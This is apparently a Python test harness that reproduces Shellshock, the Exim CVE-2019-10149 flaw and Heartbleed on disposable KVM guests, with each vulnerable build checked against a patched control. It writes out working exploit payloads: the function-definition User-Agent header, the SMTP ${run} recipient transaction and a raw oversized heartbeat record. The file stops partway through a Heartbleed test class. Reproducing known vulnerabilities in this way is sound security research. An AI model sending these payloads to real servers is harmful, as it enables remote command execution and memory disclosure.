#!/usr/bin/env python3
"""Issue #213 (M3): beyond the pilot corpus — new scenario bundles under the
SS-1..SS-7 selection protocol, executed end-to-end on real Linux/KVM
hardware, Sovereign profile, with patched negative controls.

P5 — CVE-2014-6271 (Shellshock): the in-guest httpd lane serves /cgi-bin/bash
(ScriptAlias to the staged interpreter — the same ScriptAlias/ExecCGI contract
the P2 lane ratcheted), and bash imports the CGI environment at startup, so a
function-definition-shaped `User-Agent` (`() { :;}; cmd`) executes `cmd`
inside the compromised service — the published CGI repro of the CVE (no
vulhub env; PILOT_CANDIDATES P5). Vuln artifact: bash-4.3-base (the UNPATCHED 4.3 base release; the
patch-level 4.3.25+ tarballs carry the bash43-025 fix and are refused,
run 50591601139 diagnostic); control: bash-5.1.16. The command
output/oracle is host-side (control-channel sentinel read), never a guest
self-report.

Requires scripts/kvm/build_p5_bash.py + build_p2_httpd.py and a disposable
KVM host (root + SOVEREIGN_KVM_TEST_HOST=1). Absence of hardware is a
failure, never a skip. A non-reproducing exploit records FAILED plus the
recorded limitation.
"""

import hashlib
import json
from pathlib import Path
import platform
import subprocess
import sys
import tempfile
import time
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parent))

import issue_010 as launch
import issue_017
import issue_212
import build_p2_httpd
import build_p4_openssl
import build_p5_bash
from prepare import DEST

# P5 — pre-declared transactions. The CGI interpreter (bash) imports the
# request headers as environment variables; on the vulnerable build the
# import itself executes the trailing command (CVE-2014-6271), so the
# script body is irrelevant to the exploit and is kept minimal for the
# positive control.
P5_HTTPDAEMON_ON = (b"daemon-on /lib/ld-linux-x86-64.so.2 /bin/httpd "
                    b"-DFOREGROUND -f /etc/httpd.conf")
P5_TCP_ON = b"tcp-on 8080"
# Two serving shapes (issue_213, run 50589786377 diagnostic): the staged
# static bash (bin/bash under the ScriptAlias) DOES execute as the CGI but
# never relays its stdin as commands under this cgid lane ("End of script
# output before headers: bash"), while busybox /bin/sh drives the body-as-
# commands contract the P2 lane graded. The P5 exploit needs NO body at
# all — the CVE fires at the bash startup import of the request headers,
# before any stdin read — so the positive control rides /cgi-bin/sh (the
# serving proof the M1-F2 rule requires) and the exploit transaction rides
# /cgi-bin/bash with its hostile User-Agent and an empty body; its graded
# oracle is the HOST-side control-channel sentinel, never bash's reply.
# The trailing command runs under BASH, which has no busybox applet lookup —
# the bare `id` of the P2 oracle shape is "command not found" there (runs
# 50598311555/50602229195 diagnostics). The oracle re-enters via the staged
# busybox sh, whose applet resolution serves /etc/sovereign-image.
P5_EXPLOIT_UA = b"() { :;}; /bin/sh -c id>/scratch/rce-sentinel"
P5_SH_PAYLOAD = (b'o=$(cat /etc/sovereign-image);'
                 b'printf "Content-Type: text/plain\\r\\n\\r\\n%s" "$o"')
MARKER_LINE = b"sovereign minimal image experiment v1"


def bounded(name, body):
    launch.require(len(body) <= issue_017.MAX_BODY,
                   f"{name} transaction exceeds the MAX_BODY bound")
    return body


class P5Base(issue_212.ServiceBase):
    SUFFIX = "p5"
    daemon_on = P5_HTTPDAEMON_ON
    tcp_on = P5_TCP_ON
    # Positive control = the exact P2 /cgi-bin/sh transaction (proven shape):
    # httpd + cgid + body-as-commands serving inside this guest. It proves
    # the SERVICE is serving; bash's own stdin behavior is not the oracle.
    probe_want = MARKER_LINE

    probe = property(lambda self: b"POST /cgi-bin/sh HTTP/1.0\r\nContent-Length: "
                      + str(len(P5_SH_PAYLOAD)).encode() + b"\r\n\r\n" + P5_SH_PAYLOAD)

    def _reset_sentinel(self, instance):
        # The P5 CGI oracle writes the same /scratch/rce-sentinel file; clear
        # it between transactions (tolerant when the watch is not staged).
        try:
            self.app(instance, b"sentinel-reset")
        except Exception:
            pass



class P5VulnerableTests(P5Base):
    root_key = "bash-4.3-base"

    def test_positive_control_serves_through_the_service(self):
        for instance in [self.a, self.b]:
            self.enable(instance)
            self._reset_sentinel(instance)
            self.assertEqual(self.sentinel(instance), b"")
        self.record("p5_positive_control", positive_control=True,
                    note="the P2-proven /cgi-bin/sh contract serves the marker; "
                         "the same service carries the bash ScriptAlias leg")

    def test_user_agent_function_injection_writes_the_host_read_sentinel(self):
        evidence = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            self._reset_sentinel(instance)
            self.assertEqual(self.sentinel(instance), b"")
            # Bounded in-guest diagnostic (ladder methodology): the sh CGI
            # (body-as-commands) records what User-Agent a CGI interpreter
            # actually SEES in its environment, so the selected sentinel
            # distinguishes 'header never delivered to the CGI env' from
            # 'delivery happened but the bash import never fired'. The
            # payload-only-value UA keeps the transaction inside MAX_BODY;
            # the run 50595430332 edition of this diagnostic carried an
            # empty body (a self-negating probe — recorded honestly).
            dump_body = b'echo -n "UA[$HTTP_USER_AGENT]">/scratch/rce-sentinel'
            ua_dump = (b"POST /cgi-bin/sh HTTP/1.0\r\nUser-Agent: UAX\r\nContent-Length: "
                       + str(len(dump_body)).encode() + b"\r\n\r\n" + dump_body)
            self.exploit(instance, bounded("P5 UA env dump", ua_dump))
            observed = self.sentinel(instance)
            # Probe B bypasses httpd entirely: the sh CGI spawns bash with a
            # crafted funcdef environment prefix and a FULL-PATH trailing
            # command (the 50600318935 edition learned two things: `id` is
            # not a guest PATH lookup — the P2 oracle shape never needed it —
            # and this local build SEGVs while importing a funcdef env, so
            # the trailing command never ran). The dump lands in a scratch
            # file that a follow-up sh transaction copies into the graded
            # sentinel, keeping every transaction inside MAX_BODY.
            direct_body = (b"env 'B=() { :;}; /bin/cat /etc/sovereign-cgi'"
                           b" /bin/bash>/scratch/dump 2>&1")
            direct = (b"POST /cgi-bin/sh HTTP/1.0\r\nContent-Length: "
                      + str(len(direct_body)).encode() + b"\r\n\r\n" + direct_body)
            self.exploit(instance, bounded("P5 direct bash probe", direct))
            copy_body = b"cat /scratch/dump>/scratch/rce-sentinel"
            copy = (b"POST /cgi-bin/sh HTTP/1.0\r\nContent-Length: "
                    + str(len(copy_body)).encode() + b"\r\n\r\n" + copy_body)
            self.exploit(instance, bounded("P5 dump copy", copy))
            direct_observed = self.sentinel(instance)
            # Reset the scratch sentinel so the graded uid= offer is unambiguous.
            rm_body = b"rm -f /scratch/rce-sentinel"
            rm = (b"POST /cgi-bin/sh HTTP/1.0\r\nUser-Agent: R\r\nContent-Length: "
                  + str(len(rm_body)).encode() + b"\r\n\r\n" + rm_body)
            self.exploit(instance, bounded("P5 reset", rm))
            self.assertEqual(self.sentinel(instance), b"")
            body = (b"POST /cgi-bin/bash HTTP/1.0\r\nUser-Agent: "
                    + P5_EXPLOIT_UA + b"\r\n\r\n")
            status, reply = self.exploit(instance, bounded("P5 UA injection", body))
            sentinel = self.sentinel(instance)
            self.assertTrue(sentinel.startswith(b"uid="),
                            "the injected command never ran inside the service; "
                            f"status {status!r} reply {reply[:160]!r} "
                            f"sh-observed-UA {observed[:120]!r} "
                            f"direct-bash {direct_observed[:120]!r}")
            evidence.append(dict(principal=instance[1].principal,
                                 status=status.decode(),
                                 sentinel_uid=sentinel.decode()[:16],
                                 sh_observed_ua=observed[:60].decode(),
                                 direct_bash=direct_observed[:60].decode()))
        self.record("p5_cve_2014_6271_rce",
                    exploit_result="SUCCEEDED", evidence=evidence,
                    note="bash env-import executes the injected command at "
                         "interpreter startup (CVE-2014-6271); observed "
                         "host-side via the control-channel sentinel; the "
                         "CGI reply itself is not the oracle")


class P5ControlTests(P5Base):
    root_key = "bash-5.1.16"

    def test_positive_control_serves_through_the_service_too(self):
        self.enable(self.a)
        self.record("p5_control_positive", positive_control=True)

    def test_bash_side_direct_probe_does_not_execute_on_the_control(self):
        # Fresh-review finding 2 (PR #325): a bash-side differential on the
        # control leg. The direct env-prefixed probe proves which bash
        # binary executes the funcdef trailing command — on the vulnerable
        # leg it served the marker verbatim; the FIXED bash must not.
        for instance in [self.a, self.b]:
            self.enable(instance)
            direct_body = (b"env 'B=() { :;}; /bin/cat /etc/sovereign-cgi'"
                           b" /bin/bash>/scratch/dump 2>&1")
            direct = (b"POST /cgi-bin/sh HTTP/1.0\r\nContent-Length: "
                      + str(len(direct_body)).encode() + b"\r\n\r\n" + direct_body)
            self.exploit(instance, bounded("P5 ctl direct", direct))
            copy_body = b"cat /scratch/dump>/scratch/rce-sentinel"
            copy = (b"POST /cgi-bin/sh HTTP/1.0\r\nContent-Length: "
                    + str(len(copy_body)).encode() + b"\r\n\r\n" + copy_body)
            self.exploit(instance, bounded("P5 ctl dump copy", copy))
            observed = self.sentinel(instance)
            self.assertNotIn(MARKER_LINE, observed,
                             "the fixed bash must not execute the trailing command")
            attempts = dict(principal=instance[1].principal,
                            marker_absent=True)
        self.record("p5_control_bash_direct_negative",
                    exploit_result="FAILED",
                    note="bash-side differential: same funcdef environment on "
                         "bash-5.1.16 serves no marker",
                    attempts=attempts)

    def test_identical_transactions_do_not_reproduce(self):
        attempts = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            self._reset_sentinel(instance)
            self.assertEqual(self.sentinel(instance), b"")
            body = (b"POST /cgi-bin/bash HTTP/1.0\r\nUser-Agent: "
                    + P5_EXPLOIT_UA + b"\r\n\r\n")
            status, reply = self.exploit(instance, bounded("P5 ctl", body))
            # The identical transaction on the fixed interpreter: the import
            # completes harmlessly and no sentinel may appear. The serving
            # path is proven separately by the positive control above.
            sentinel = self.sentinel(instance)
            self.assertEqual(sentinel, b"",
                             "no sentinel may exist on the patched control")
            attempts.append(dict(principal=instance[1].principal,
                                 status=status.decode(),
                                 sentinel_written=False))
        self.record("p5_patched_control_no_reproduction",
                    exploit_result="FAILED",
                    note="identity claim holds: same bytes, no reproduction "
                         "on bash-5.1.16",
                    attempts=len(attempts), evidence=attempts)


def transaction_images_p5(key):
    """Build httpd + bash for `key` and pack the P5 scenario image."""
    build_p2_httpd.main("httpd-2.4.49")
    httpd_report = issue_212.read_report(build_p2_httpd.REPORT)
    if httpd_report["outcome"] != "OBTAINED":
        print(json.dumps(dict(scenario="P5", artifact=key,
                              replacement=httpd_report["outcome"],
                              reason=httpd_report.get("reason", ""))))
        return None, '', 0
    build_p5_bash.main(key)
    bash_report = issue_212.read_report(build_p5_bash.REPORT)
    if bash_report["outcome"] != "OBTAINED":
        print(json.dumps(dict(scenario="P5", artifact=key,
                              replacement=bash_report["outcome"],
                              reason=bash_report.get("reason", ""))))
        return None, '', 0
    busybox = launch.ASSETS / "image-busybox"
    launch.require(busybox.is_file(), "the staged busybox is missing")
    launch.require(httpd_report.get("library_paths"),
                   "the httpd lane recorded no ldd closure")
    bash_closure = bash_report.get("library_paths", {})
    for name in bash_closure:
        launch.require((DEST / f"bash-libs-{key}" / name).is_file(),
                       f"the bash closure is incomplete: {name} is missing")
    bash_staged = Path(bash_report["staged"])
    launch.require(bash_staged.is_file(), f"the staged bash is missing: {bash_staged}")
    # The guest-image builder refuses any bin/ payload that is not an ELF, and
    # non-bin/ payloads pack 0o444 — so the CGI surface is the interpreter
    # itself (bin/bash, the ScriptAlias target, reading the request body as
    # commands, the exact P2 /cgi-bin/sh contract), never a text script.
    payloads = issue_212.image_payloads(
        ("etc/httpd.conf", str(DEST / "httpd-scenario.conf")),
        ("bin/sh", str(busybox)),
        ("bin/cat", str(busybox)),
        ("bin/bash", str(bash_staged)),
        ("etc/sovereign-cgi", issue_212.cgi_marker_file()),
    )
    manifest = dict(
        interpreter=httpd_report["staged"],
        libraries=[{"destination": f"lib/{name}",
                    "source": httpd_report["library_paths"][name],
                    "sha256": digest}
                   for name, digest
                   in httpd_report.get("libraries", {}).items()],
        payloads=payloads,
    )
    manifest["interpreter_destination"] = "bin/httpd"
    root = issue_212.pack_image("p5", key, bash_report, manifest)
    # Fresh-review finding 1 (PR #325): the image carries two actors, so the
    # bundle records BOTH digests under distinct names and binary_sha256 is
    # the SCENARIO artifact (the CVE actor = bash), never the interpreter.
    return (root, bash_report["binary_sha256"], len(manifest["payloads"]),
            dict(httpd_binary_sha256=httpd_report["binary_sha256"],
                 httpd_config_sha256=httpd_report["config_sha256"],
                 bash_source_sha256=bash_report["source_sha256"]))




# P7 — CVE-2019-10149 (Exim The Return of the WIZard), imported from the
# Debian stretch snapshot (daemon-light 4.89-2+deb9u3 vulnerable / u7
# DSA-4469-1 fixed control, the same source pair). The daemon runs on the
# guest loopback; SMTP transactions ride the same fixture TCP bridge as the
# P2 HTTP transactions (the ingress forwards the body verbatim, so the SMTP
# verbs are just body bytes). The recipient contains the classic pipe
# address form; exim's delivery path executes it via the configured pipe
# transport. Oracle: host-side control-channel sentinel, never guest
# self-report (the M1 discipline).
import import_p7_exim

# The staged config is /etc/exim4.conf; the Debian binary's compiled-in
# CONFIGURE_FILE list (/etc/exim4/exim4.conf:/var/lib/exim4/config.autogenerated)
# never names it, so the daemon is started with an explicit -C (root is a
# trusted exim user; runs 50632329170/50630027433 diagnosed the cascade:
# missing config file -> compiled-in /var log dir missing -> panic-log abort).
# Boot through a staged wrapper (payload files under etc/ read fine even at
# 0o444, and /bin/sh needs no exec bit): the daemon's argv is whitespace-split
# (no quoting), and exim writes configuration errors ONLY through its panic
# log, whose compiled-in /var path is missing on the read-only inventory —
# so the wrapper records -bV config diagnostics on /dev/console first and
# exec's the daemon with stderr captured under /scratch.
P7_HTTPDAEMON_ON = b"daemon-on /bin/sh /etc/p7-run.sh"
P7_RUN_SH = (b"""#!/bin/sh
OUT=/scratch/rce-sentinel
echo step0-arm > $OUT
{ /lib/ld-linux-x86-64.so.2 /bin/exim4 -bV 2>&1 | tail -2; } > /scratch/p7v.out 2>&1
echo step1-v > $OUT
/lib/ld-linux-x86-64.so.2 /bin/exim4 -C /etc/exim4.conf -bV > /scratch/rA.out 2>&1; rcA=$?
echo step2-a > $OUT
grep -v '^allow_pipe$' /etc/exim4.conf > /scratch/cand-b
/lib/ld-linux-x86-64.so.2 /bin/exim4 -C /scratch/cand-b -bV > /scratch/rB.out 2>&1; rcB=$?
echo step3-b > $OUT
sed 's/^allow_pipe$/allow_defer/' /etc/exim4.conf > /scratch/cand-c
/lib/ld-linux-x86-64.so.2 /bin/exim4 -C /scratch/cand-c -bV > /scratch/rC.out 2>&1; rcC=$?
echo step4-c > $OUT
sed -e 's/^driver = redirect$/driver = accept/' -e '/^allow_pipe$/d' -e '/^data = .*/d' /etc/exim4.conf > /scratch/cand-d
/lib/ld-linux-x86-64.so.2 /bin/exim4 -C /scratch/cand-d -bV > /scratch/rD.out 2>&1; rcD=$?
echo step5-d > $OUT
# Publish compactly: the fixture sentinel read rejects any file larger than
# MAX_BODY (128), so the matrix is one rc line plus a 100-byte error tail.
{ echo A=$rcA B=$rcB C=$rcC D=$rcD; tail -c 100 /scratch/rA.out; } > $OUT 2>&1
# Run 50731953277 (delivery channel): the queued ${run} recipient froze
# 'unknown user' without visible expansion. Router-level debug shows the
# actual expansion of data = $local_part during delivery routing.
/lib/ld-linux-x86-64.so.2 /bin/exim4 -C /etc/exim4.conf -d-all+route -bd -odb -q2m 2>&1 | sed 's/^/P7DBG: /' > /dev/console &
# If no run has fired within 12s (the graded reads all happen earlier),
# publish exim's own main-log tail as the delivery diagnosis. log_file_path
# is /scratch/%s and exim's log_names table substitutes 'main', so the file
# is /scratch/main (a 'mainlog' name is read as a fallback only).
( sleep 12; if [ ! -e $OUT ]; then { echo M:; tail -c 120 /scratch/main 2>/dev/null; } > $OUT 2>&1; fi ) &
sleep 400 & wait $!
""")
P7_TCP_ON = b"tcp-on 25"
P7_PROBE_SMTP = (b"EHLO p7\r\nMAIL FROM:<a@sovereign.p7>\r\n"
                 b"RCPT TO:<probe@sovereign.p7>\r\nDATA\r\n\r\n.\r\nQUIT\r\n")
# The canonical CVE-2019-10149 transaction (Qualys 'The Return of the WIZard',
# 2019-06-05): the vulnerable expansion lives in deliver_message() and only
# runs when process_recipients != RECIP_ACCEPT, which the published loop
# counter reaches after received_headers_max Received headers; the recipient
# domain must be one of exim's local domains. The transaction encodes space,
# quote and '>' as \x.. expansion escapes (raw quotes/spaces are 501 per runs
# 50698965618/50701394248). To fit the 128-byte host transaction bound the
# config lowers received_headers_max to 1 — the receive-phase loop check is
# received_count > received_headers_max (receive.c), so TWO incoming
# Received headers reach RECIP_FAIL_LOOP; the DATA carries them — and the
# config adds the one-byte local domain 'l'. The shell command has no
# internal spaces, so the ${run} argument split needs no quotes; only '>'
# is escaped for the SMTP parser.
P7_EXPLOIT_SMTP = (b"MAIL FROM:<>\r\n"
                   rb"RCPT TO:<${run{\x2Fbin\x2Fsh\x20-c\x20id"
                   rb"\x3E\x2Fscratch\x2Frce-sentinel}}@l>" + b"\r\n"
                   b"DATA\r\nReceived:\r\nReceived:\r\n.\r\n")
P7_COND = (b"""primary_hostname = sovereign.p7
domainlist local_domains = @ : localhost : l
# Received-headers loop counter: 1 makes the CVE-2019-10149 trigger
# deterministic within the 128-byte host transaction bound (one Received
# header in the exploit transactions DATA).
received_headers_max = 1
spool_directory = /scratch/spool
log_file_path = /scratch/%s
# The fixture relay writes the whole transaction before reading any reply;
# exim's client-synchronization check (run 50690956509: 554 SMTP
# synchronization error) rejects that batching, so it is disabled for this
# bounded-vuln lab loop.
smtp_enforce_sync = false
# Run 50693715634 / 50695973410: MAIL was deferred with '452 Space shortage,
# please try later' and the spool knobs at 0 did not clear it, so the failing
# branch is the log-directory check (exim 4.89 globals.c defaults:
# check_log_space = 10MB, check_log_inodes = 100; the scratch tmpfs holds
# less than 10MB free, so every MAIL fails it). All four statvfs gates are
# disabled for this bounded lab loop.
check_spool_space = 0
check_spool_inodes = 0
check_log_space = 0
check_log_inodes = 0
write_rejectlog = false
# Run 50715108166: the 12s wrapper diagnostic revealed /scratch/mainlog does
# not exist; log_selector = -all suppressed every log write, so the delivery
# left no trace for the delivery-channel diagnosis. Logging stays on; the
# disk pressure it adds is bounded by the small lab loop.
# Run 50720726435, from the main log via the wrapper channel: PH re-exec of
# exim (/usr/sbin/exim4) with -Mc failed. The delivery process re-execs
# exim_path before routing, and the compiled-in path does not exist in this
# guest (the binary is staged at /bin/exim4). exim_path is a runtime option
# (readconf.c), so the delivery can find its own executable.
exim_path = /bin/exim4
smtp_accept_max = 4
daemon_smtp_ports = 25
qualify_domain = sovereign.p7
never_users =
no_local_from_check
untrusted_set_sender = *
# Run 50707185177: acl_check_internal() treats an unbound name as an
# implicit DENY ('ACL is NULL: implicit DENY'), so every RCPT was refused
# '550 Administrative prohibition' and nothing ever queued. Bind the accept
# ACL to the RCPT phase.
acl_smtp_rcpt = acl_rcpt
begin acl
acl_rcpt:
  accept
begin routers
local_redirect:
driver = redirect
# Run 50688625742 candidate matrix: A(allow_pipe)=unknown option error;
# B(drop)=valid; C(allow_defer)=valid. Exim 4 permits pipe special local
# parts by default (forbid_pipe unset), so the line is simply absent.
data = $local_part
pipe_transport = local_pipe
file_transport = local_file
cannot_route_message = unknown user
begin transports
local_pipe:
driver = pipe
return_output
log_defer_output = false
local_file:
driver = appendfile
file = /scratch/deliv
user = Debian-exim
""")
P7_PASSWD = b"root:x:0:0:root:/root:/bin/false\nDebian-exim:x:65534:65534::/scratch:/bin/false\n"
P7_GROUP = b"root:x:0:\nDebian-exim:x:65534:\n"
P7_NSSWITCH = b"passwd: files db\ngroup: files db\n"
P7_HOSTS = b"127.0.0.1 localhost sovereign.p7\n"


class P7Base(issue_212.ServiceBase):
    SUFFIX = "p7"
    console_keep = issue_212.ServiceBase.console_keep + b"|" + b"|".join(
        [b"exim", b"Exim", b"arm_daemon", b"wrapper", b"===", b"P7CONF",
         b"non-existent configuration", b"p7-step", b"A-rc", b"B-rc", b"C-rc", b"D-rc",
         b"P7DBG"])
    daemon_on = P7_HTTPDAEMON_ON
    tcp_on = P7_TCP_ON
    probe = P7_PROBE_SMTP
    probe_want = b"250"

    def enable(self, instance):
        # Arm happens exactly once (issue_212.enable); on a serving failure,
        # surface the wrapper's sentry-channel diagnostics before failing.
        try:
            issue_212.ServiceBase.enable(self, instance)
        except AssertionError as failure:
            try:
                diag = self.app(instance, b"sentinel")
            except Exception:
                diag = b''
            raise AssertionError(
                "P7 serving failed; sentinel channel: "
                f"{diag[:1600]!r} / {failure}") from failure
        self._reset_sentinel(instance)

    def _reset_sentinel(self, instance):
        try:
            self.app(instance, b"sentinel-reset")
        except Exception:
            pass
    def _shock(self, tag):
        return bounded(tag, P7_EXPLOIT_SMTP)


class P7VulnerableTests(P7Base):
    root_key = "exim-4.89-deb9u3"

    def test_smtp_service_accepts_and_delivers(self):
        for instance in [self.a, self.b]:
            self.enable(instance)
            status, reply = self.exploit(instance, bounded("P7 probe", P7_PROBE_SMTP))
            self.assertIn(b"250", reply, "the SMTP service did not accept the probe message")
            self.assertTrue(self.sentinel(instance) == b"",
                            "the probe must not write the exploit sentinel")
        self.record("p7_positive_control_smtp", positive_control=True,
                    note="the SMTP service accepts and delivers a plain message")

    def test_pipe_recipient_executes_and_writes_the_host_read_sentinel(self):
        evidence = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            self._reset_sentinel(instance)
            self.assertEqual(self.sentinel(instance), b"")
            status, reply = self.exploit(instance, self._shock("P7 pipe rcpt"))
            time.sleep(2.0)
            sentinel = self.sentinel(instance)
            if not sentinel.startswith(b"uid="):
                # The wrapper publishes exim's own mainlog tail into the
                # channel at 12s (only when no run fired); wait for it so the
                # delivery diagnosis is part of the failure message.
                time.sleep(10)
                self.fail("the pipe recipient never delivered: "
                          f"status {status!r} reply {reply!r} "
                          f"delivery-channel {self.sentinel(instance)!r}")
            evidence.append(dict(principal=instance[1].principal,
                                 status=status.decode(),
                                 sentinel_uid=sentinel.decode()[:16]))
        self.record("p7_cve_2019_10149_rce",
                    exploit_result="SUCCEEDED", evidence=evidence,
                    note="pipe-recipient address executed via the daemon's "
                         "own delivery path (CVE-2019-10149); observed "
                         "host-side via the control-channel sentinel")


class P7ControlTests(P7Base):
    root_key = "exim-4.89-deb9u7"

    def test_smtp_service_accepts_and_delivers_too(self):
        self.enable(self.a)
        status, reply = self.exploit(self.a, bounded("P7 ctl probe", P7_PROBE_SMTP))
        self.assertIn(b"250", reply, "the fixed daemon did not accept the probe")
        self.record("p7_control_positive", positive_control=True)

    def test_identical_pipe_recipient_does_not_execute(self):
        attempts = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            self._reset_sentinel(instance)
            self.assertEqual(self.sentinel(instance), b"")
            status, reply = self.exploit(instance, self._shock("P7 ctl pipe"))
            time.sleep(2.0)
            self.assertNotIn(b"uid=", self.sentinel(instance),
                             "the fixed daemon executed the pipe recipient")
            attempts.append(dict(principal=instance[1].principal,
                                 status=status.decode(),
                                 sentinel_written=False))
        self.record("p7_patched_control_no_reproduction",
                    exploit_result="FAILED",
                    note="identity claim holds: same SMTP bytes, DSA-4469-1 fix "
                         "refuses the pipe-recipient address",
                    attempts=len(attempts), evidence=attempts)


def transaction_images_p7(key):
    """Import the exim deb stack for `key` and pack the P7 scenario image."""
    # The image keys are the scenario keys; the import lane takes
    # vulnerable|fixed (build_p5_bash, by contrast, uses the artifact keys).
    import_p7_exim.main('fixed' if 'deb9u7' in key else 'vulnerable')
    report = issue_212.read_report(import_p7_exim.REPORT)
    if report["outcome"] != "OBTAINED":
        print(json.dumps(dict(scenario="P7", artifact=key,
                              replacement=report["outcome"],
                              reason=report.get("reason", ""))))
        return None, '', 0, dict()
    exim_staged = Path(report["staged"])
    launch.require(exim_staged.is_file(), f"the staged exim is missing: {exim_staged}")
    conf = tempfile.NamedTemporaryFile("w+b", suffix="-exim4.conf", delete=False)
    conf.write(P7_COND)
    conf.close()
    passwd = tempfile.NamedTemporaryFile("w+b", suffix="-passwd", delete=False)
    passwd.write(P7_PASSWD)
    passwd.close()
    group = tempfile.NamedTemporaryFile("w+b", suffix="-group", delete=False)
    group.write(P7_GROUP)
    group.close()
    nsswitch = tempfile.NamedTemporaryFile("w+b", suffix="-nsswitch", delete=False)
    nsswitch.write(P7_NSSWITCH)
    nsswitch.close()
    hosts = tempfile.NamedTemporaryFile("w+b", suffix="-hosts", delete=False)
    hosts.write(P7_HOSTS)
    hosts.close()
    runsh = tempfile.NamedTemporaryFile("w+b", suffix="-p7-run", delete=False)
    runsh.write(P7_RUN_SH)
    runsh.close()
    busybox = launch.ASSETS / "image-busybox"
    payloads = issue_212.image_payloads(
        ("etc/exim4.conf", str(conf.name)),
        ("etc/passwd", str(passwd.name)),
        ("etc/group", str(group.name)),
        ("etc/nsswitch.conf", str(nsswitch.name)),
        ("etc/hosts", str(hosts.name)),
        ("etc/p7-run.sh", str(runsh.name)),
        ("bin/sh", str(busybox)),
        ("bin/cat", str(busybox)),
        ("bin/id", str(busybox)),
    )
    libraries = [{"destination": f"lib/{name}", "source": str(DEST / name),
                  "sha256": sha}
                 for name, sha in report["binaries"].items()
                 if name not in ("exim4", "ldd_summary", "ldd_lines",
                                 "interp_relocation", "source_deb_sha256")]
    manifest = dict(
        interpreter=str(exim_staged),
        libraries=libraries,
        payloads=payloads,
        interpreter_destination="bin/exim4",
    )
    root = issue_212.pack_image("p7", key, report, manifest)
    # Run-review naming fix: 'source_deb_sha256' once carried the staged
    # (PT_INTERP-relocated) digest; the staged bytes live under
    # 'staged_binary_sha256' and the pristine deb digest (verified by the
    # download pin check) under 'source_deb_sha256'.
    return (root, report["binaries"]["exim4"], len(manifest["payloads"]),
            dict(staged_binary_sha256=report["binaries"]["exim4"],
                 source_deb_sha256=report["binaries"]["source_deb_sha256"],
                 closure_count=len(libraries)))

# --- P4 (CVE-2014-0160, Heartbleed) ------------------------------------------
# The client is raw bytes through the fixture TCP relay (no TLS stack on the
# host side); every transaction stays inside the 128-byte host bound.
# Design, verified against the pinned 1.0.1c source:
#   - tls1_process_heartbeat (ssl/t1_lib.c) carries NO negotiation check and
#     NO handshake-state check; ssl3_read_bytes dispatches TLS1_RT_HEARTBEAT
#     pre-handshake, so the client never sends a ClientHello.
#   - the leak is the response memcpy(bp, pl, payload) with payload copied
#     from the record buffer (rbuf): the response head -- the only bytes the
#     relay reads (MAX_BODY cap) -- is [type][len][rbuf+8 ...], so bytes the
#     previous connection left in rbuf appear in the truncated reply.
#   - the secret is seeded by a prior connection: one plaintext app-data
#     record (rejected as an unexpected record -- s_socket's do_server loop
#     re-accepts, run-verified) whose bytes persist in the fixed rbuf.
#   - 1.0.1g (the complete fix) bounds the echo to the request; its reply
#     cannot contain the seeded marker.
P4_TLS_APP_HDR = b"\x17\x03\x01"
P4_SECRET_MARKER = b"sovereign-p4-secret-marker"
# The seed is a VALID ClientHello whose random field carries the marker: an
# unexpected-record seed would trip s_server's SSL_accept error path and exit
# the daemon (run 50811779752's srv.err tail: 'shutdown accept socket'), while
# this shape serves the handshake flight, leaves the server looping, and
# parks the marker in the persistent record buffer (rbuf[17..43], below the
# The heartbeat carries the marker IN its declared-65535 payload: the
# vulnerable memcpy echoes the payload first (so the marker opens the reply)
# and then overruns the 32-byte record into kilobytes of process memory --
# graded by the overrun length plus the marker; the 1.0.1g control rejects
# the oversized payload and replies nothing. The prior-connection hello
# stays as the rbuf-warming differential setup (N2), not as the oracle.
P4_SECRET_RECORD = (bytes([0x16, 0x03, 0x01, 0x00, 0x2f])
                    + bytes([0x01, 0x00, 0x00, 0x2b, 0x03, 0x01])
                    + b"P4" * 16
                    + bytes([0x00, 0x00, 0x02, 0x00, 0x2f, 0x01, 0x00, 0x00, 0x00]))
P4_HB_TXN = (b"\x18\x03\x01"
             + b"\x00\x20"
             + b"\x01" + b"\xff\xff"
             + P4_SECRET_MARKER + b"PPP")
P4_CLIENT_HELLO = (bytes([0x16, 0x03, 0x01, 0x00, 0x2f,
                          0x01, 0x00, 0x00, 0x2b, 0x03, 0x01])
                   + b"P4" * 16
                   + bytes([0x00, 0x00, 0x02, 0x00, 0x2f, 0x01, 0x00, 0x00, 0x00]))
P4_DAEMON_ON = b"daemon-on /bin/sh /etc/p4-arm.sh"
# The fixture reply wire lossifies and length-strictly caps binary replies
# (run 50794968652: 502; and busybox nc dropped every reply on its stdin-EOF
# close — three variants zero bytes, run 50831306438), so the client is a
# statically compiled stage-instrument: scripts/kvm/p4client.c, built by the
# builder on the runner, sends the byte-exact staged transactions to the
# in-guest s_server on the guest loopback with poll-bounded reads and
# publishes UP/N1/N2/N3 plus a bounded heartbeat-reply prefix through the
# sentinel channel (the P7 oracle contract). The arm wraps it: the daemon
# shell starts s_server in the background and execs the client. -quiet is
# load-bearing: in 1.0.1 sv_body (apps/s_server.c, the !s_quiet gate at the
# client-read close), an unterminated quiet-less server treats its first
# closed connection as 'i <= 0' and exits the listener (ret=-11,
# close_accept_socket — run 50864269994's SRV tail).
P4_RUN_SH = (b"""#!/bin/sh
{ /lib/ld-linux-x86-64.so.2 /bin/openssl s_server -accept 443 \\
  -cert /etc/p4-c.pem -key /etc/p4-k.pem -quiet 2>/scratch/srv.err & }
exec /lib/ld-linux-x86-64.so.2 /bin/p4client
""")
class P4Base(issue_212.ServiceBase):
    SUFFIX = "p4"
    daemon_on = P4_DAEMON_ON

    def enable(self, instance):
        # The serving/leak facts ride the client's sentinel publication; the
        # fixture wire probe would depend on the lossy reply round-trip.
        self.assertEqual(self.app(instance, self.daemon_on), b"OK")

    def wait_evidence(self, instance, deadline_seconds=70.0):
        """Poll the sentinel channel until the client publishes its facts."""
        deadline = time.monotonic() + deadline_seconds
        last = self.sentinel(instance)
        while time.monotonic() < deadline and b"UP=" not in last:
            time.sleep(1.0)
            last = self.sentinel(instance)
        if b"UP=" not in last:
            try:
                last += b" PEEK=" + self.app(instance, b"daemon-peek")[:80]
            except Exception as error:
                last += f" PEEK=unavailable:{error!r}".encode()[:96]
        return last


class P4VulnerableTests(P4Base):
    root_key = "openssl-1.0.1c"

    def test_positive_control_probes_serving(self):
        for instance in [self.a, self.b]:
            self.enable(instance)
            view = self.wait_evidence(instance)
